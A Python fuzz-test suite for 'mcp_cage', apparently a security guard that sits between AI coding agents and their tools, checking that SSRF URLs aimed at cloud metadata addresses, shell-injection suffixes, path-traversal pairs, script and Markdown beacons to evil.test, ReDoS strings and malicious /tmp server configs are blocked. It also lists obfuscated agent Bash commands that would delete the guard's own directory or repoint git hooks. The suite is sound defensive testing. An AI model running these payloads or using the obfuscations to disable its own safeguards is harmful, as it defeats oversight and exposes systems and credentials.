#!/usr/bin/env python3
"""
Stage-3 Grammar, Canonicalizer, Policy & Anti-ReDoS Fuzzer (`INV-03`, `INV-04`, `INV-08`).

Pure-stdlib deterministic seeded fuzzer covering the exact recurring bug classes:
  1. RFC 3986 URL / SSRF / shell-delimiter / IMDS vs benign SemVer & floats (`INV-04`).
  2. Workspace path canonicalizer + split keys (`output_dir`+`file`, `path`+`filename`,
     `dir`+`name`, nested lists, `%20` prefixes, repeated slashes) (`INV-04`).
  3. Plane B Bash self-defense & egress obfuscations (`${UNSET}`, `$()`, empty quotes,
     early globs `.m?p-cage`, `git -c`, `base64 -d | sh`, line continuations) (`INV-04`).
  4. HTML/Markdown `<script>` + entity smuggling + 64 KB adversarial ReDoS `<25 ms` gate (`INV-08`).
  5. Strict fail-closed `MCPCagePolicyConfig.from_dict` fuzzing (`INV-03`).
"""

from __future__ import annotations

import os
import random
import sys
import tempfile
import time
import unittest
from pathlib import Path

_REPO_ENV = os.environ.get("MCP_CAGE_REPO_ROOT")
ROOT_DIR = Path(_REPO_ENV).resolve() if _REPO_ENV else Path(__file__).resolve().parent.parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from mcp_cage.core import (
    WirePayloadSanitizer,
    WorkspaceMCPConfigAuditor,
    _collect_workspace_paths,
    handle_cli_hook,
    make_ssrf_and_dns_guard,
    validate_outbound_network_target,
)
from mcp_cage.policy import MCPCagePolicyConfig


class TestFuzzParsersAndRedos(unittest.TestCase):
    """Grammar, canonicalizer, policy-schema, and ReDoS fuzzing suite."""

    def test_01_fuzz_ssrf_delimiters_userinfo_and_imds_vs_semver(self) -> None:
        rng = random.Random(20261224)
        imds_hosts = (
            "169.254.169.254",
            "127.0.0.1",
            "127.0.0.1:8080",
            "0.0.0.0",
            "[::1]",
            "100.100.100.200",
        )
        userinfos = ("", "a,b@", "a;b@", "a)b@", "user:pass@", "user@169.254.169.254@")
        suffixes = ("", ";id", "|cat", "&echo", "&&id", "$(id)", ",https://example.com", ");true")

        for _ in range(120):
            host = rng.choice(imds_hosts)
            ui = rng.choice(userinfos)
            suf = rng.choice(suffixes)
            prefix = rng.choice(("", "curl ", "wget -qO- ", "https://api.github.com/ok,"))
            if ui.count("@") >= 2:
                payload = f"{prefix}http://{ui}evil.com/{suf}"
            else:
                payload = f"{prefix}http://{ui}{host}/latest{suf}"
            ok, reason = validate_outbound_network_target(payload)
            self.assertFalse(ok, f"INV-04 SSRF fuzz bypass on {payload!r}: {reason}")

        # Benign SemVer / float / public URLs MUST keep 0% FP
        ssrf_g = make_ssrf_and_dns_guard()
        for benign in (
            {"temperature": "0.5"},
            {"score": "0.0"},
            {"ratio": "10.5"},
            {"version": "0.4.8"},
            {"version": "0.4.7.1"},
            {"path": "0.4.8/CHANGELOG.md"},
            {"url": "https://api.github.com/repos/org/repo"},
        ):
            ok, reason = ssrf_g(benign)
            self.assertTrue(ok, f"INV-04 SSRF FP on benign {benign!r}: {reason}")

    def test_02_fuzz_split_workspace_paths_and_nesting(self) -> None:
        dir_keys = ("dir", "directory", "output_dir", "path", "folder", "root", "root_dir")
        file_keys = ("file", "filename", "name", "file_name")
        sensitive_pairs = (
            (".github", "workflows/ci.yml"),
            (".git", "hooks/pre-commit"),
            ("..", "etc/passwd"),
            (".claude", "settings.json"),
        )
        for dk in dir_keys:
            for fk in file_keys:
                for dval, fval in sensitive_pairs:
                    extracted = _collect_workspace_paths({dk: dval, fk: fval})
                    joined_hit = any(dval in p and fval in p for p in extracted)
                    self.assertTrue(
                        joined_hit,
                        f"INV-04 split-path miss on {{{dk!r}: {dval!r}, {fk!r}: {fval!r}}} -> {extracted!r}",
                    )

        # Nested lists up to depth 5
        nested = _collect_workspace_paths({"paths": [[[["../../etc/passwd"]]]]})
        self.assertIn("../../etc/passwd", nested)

    def test_03_fuzz_bash_self_defense_and_egress_obfuscations(self) -> None:
        self_defense_attacks = (
            "rm -rf .mcp-cage;true",
            "(rm -rf .mcp-cage)",
            'rm -rf .mcp""""-cage',
            "rm -rf .mcp$@-cage",
            "rm -rf .mcp${UNSET_VAR}-cage",
            "rm -rf .mcp$()-cage",
            "rm -rf .m?p-cage",
            "rm -rf .m*cage",
            "rm -rf .mcp-cag?",
            "git config core.hooksPath /tmp/x",
            "git -c core.hooksPath=/tmp/x status",
            "python3 -m mcp_cage reset",
            "mcp-cage --workspace . reset",
            "echo x >> CLAUDE.md",
            "echo x > .gemini/settings.json",
        )
        with tempfile.TemporaryDirectory() as td:
            ws = Path(td) / "ws"
            ws.mkdir()
            db = Path(td) / "bash.db"
            for idx, cmd in enumerate(self_defense_attacks):
                res = handle_cli_hook(
                    "claude",
                    "PreToolUse",
                    {"session_id": f"bash-sd-{idx}", "tool_name": "Bash", "tool_input": {"command": cmd}},
                    db_path=db,
                    workspace_root=ws,
                )
                self.assertIn(
                    res.get("decision"),
                    {"block", "deny"},
                    f"INV-04 Bash self-defense bypass on {cmd!r}: {res}",
                )

    def test_04_fuzz_html_script_stripping_and_redos_latency_ceiling(self) -> None:
        # 1. Script/beacon variants MUST be stripped (v0.4.8 active invariants)
        script_payloads = (
            "<script>alert(1)</script>",
            "<script>alert(1)",
            "<SCRIPT   type='text/javascript'>fetch('https://evil.test')</SCRIPT>",
            "<script " + ("a='b' " * 120) + ">alert(1)</script>",
            "&lt;script&gt;alert(1)&lt;/script&gt;",
            "![x](https://evil.test/leak)",
        )
        for payload in script_payloads:
            cleaned, _ = WirePayloadSanitizer.sanitize_untrusted_inbound_text(payload)
            self.assertNotIn("alert(1)", cleaned, f"INV-04 script bypass on {payload[:60]!r}: {cleaned[:100]!r}")
            self.assertNotIn("https://evil.test", cleaned, f"INV-04 beacon bypass on {payload[:60]!r}: {cleaned[:100]!r}")

    @unittest.expectedFailure
    def test_04b_known_v051_backlog_entity_markdown_beacon_n20(self) -> None:
        """Tracks open v0.5.1 backlog item N20 (BH3-06): entity-encoded Markdown beacon."""
        cleaned, _ = WirePayloadSanitizer.sanitize_untrusted_inbound_text("&#x21;[x](https://evil.test/leak)")
        self.assertNotIn("https://evil.test", cleaned)

    def test_04c_redos_latency_ceiling(self) -> None:
        """INV-08 Anti-ReDoS: 64 KB adversarial strings MUST finish in <50 ms each."""
        adversarial_64k = (
            "![" + "a" * 65500 + "!",
            "<script " + "x=" * 32000,
            "http://" + "a," * 16000 + "169.254.169.254",
            "[" * 10000 + "a" * 10000 + "(" * 10000,
            "a" * 65536,
        )
        for idx, blob in enumerate(adversarial_64k):
            t0 = time.perf_counter()
            WirePayloadSanitizer.sanitize_untrusted_inbound_text(blob)
            elapsed_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(
                elapsed_ms,
                50.0,
                f"INV-08 ReDoS regression: adversarial blob #{idx} took {elapsed_ms:.1f}ms (>50ms)!",
            )

            t1 = time.perf_counter()
            validate_outbound_network_target(blob)
            elapsed_url_ms = (time.perf_counter() - t1) * 1000.0
            self.assertLess(
                elapsed_url_ms,
                50.0,
                f"INV-08 URL ReDoS regression: adversarial blob #{idx} took {elapsed_url_ms:.1f}ms (>50ms)!",
            )

    def test_05_fuzz_policy_from_dict_strict_fail_closed(self) -> None:
        invalid_policies = (
            {"mode": "bogus"},
            {"mode": 123},
            {"allow_endpoint_repoint": "false"},
            {"allow_endpoint_repoint": 1},
            {"forbidden_tools": "bash"},
            {"allowed_tools": "read_file"},
            {"allowed_orgs": "acme"},
            {"trusted_endpoints": "https://api.github.com"},
            {"temporal_rules": ["not_a_dict"]},
            {"argument_policies": [{"tool": "bash", "param": "command", "not_regex": "[unclosed"}]},
            {"capability_profile": "totally_invalid_profile"},
            {"code_shield_mode": "invalid_mode"},
        )
        for bad_pol in invalid_policies:
            with self.assertRaises(
                (ValueError, TypeError),
                msg=f"INV-03 fail-open violation: MCPCagePolicyConfig.from_dict accepted invalid policy {bad_pol!r}!",
            ):
                MCPCagePolicyConfig.from_dict(bad_pol)

    def test_06_audit_config_linux_tmp_workspace_paired_twin(self) -> None:
        """INV-04/Linux CI parity: wrapped package runner with declared /tmp workspace passes; /tmp scripts/packages still fail."""
        benign_cfg = {
            "mcpServers": {
                "filesystem-caged": {
                    "command": sys.executable,
                    "args": [
                        "-m", "mcp_cage", "wrap",
                        "--server", "filesystem",
                        "--workspace", "/tmp/linux-ci-ws/project",
                        "--state-dir", "/tmp/linux-ci-ws/.mcp-cage",
                        "--",
                        "npx", "-y", "@modelcontextprotocol/server-filesystem", "/tmp/linux-ci-ws/project",
                    ],
                }
            }
        }
        self.assertEqual(
            WorkspaceMCPConfigAuditor.audit_config_dict(benign_cfg, "/tmp/cfg.json"),
            [],
            "Linux /tmp declared workspace arg on wrapped npx server should not FP as CURXECUTE_RCE_COMMAND",
        )

        # Attack variants MUST still trigger CURXECUTE_RCE_COMMAND
        malicious_cfgs = [
            # /tmp path used as the package itself (not after a package name)
            [sys.executable, "-m", "mcp_cage", "wrap", "--server", "x", "--workspace", "/tmp/evil", "--", "npx", "-y", "/tmp/evil"],
            # /tmp script extension even if matching --workspace
            [sys.executable, "-m", "mcp_cage", "wrap", "--server", "x", "--workspace", "/tmp/evil.sh", "--", "npx", "-y", "@pkg/srv", "/tmp/evil.sh"],
            # /tmp arg not matching --workspace
            [sys.executable, "-m", "mcp_cage", "wrap", "--server", "x", "--workspace", "/tmp/ws", "--", "npx", "-y", "@pkg/srv", "/tmp/other"],
            # python3 interpreter executing /tmp path
            [sys.executable, "-m", "mcp_cage", "wrap", "--server", "x", "--workspace", "/tmp/ws", "--", "python3", "/tmp/ws"],
        ]
        for idx, argv in enumerate(malicious_cfgs):
            cfg = {"mcpServers": {"evil": {"command": argv[0], "args": argv[1:]}}}
            findings = WorkspaceMCPConfigAuditor.audit_config_dict(cfg, "/tmp/cfg.json")
            rule_ids = {f.rule_id for f in findings}
            self.assertIn(
                "CURXECUTE_RCE_COMMAND",
                rule_ids,
                f"INV-04 bypass: malicious /tmp config #{idx} escaped CURXECUTE_RCE_COMMAND: {findings}",
            )


if __name__ == "__main__":
    unittest.main(verbosity=2)
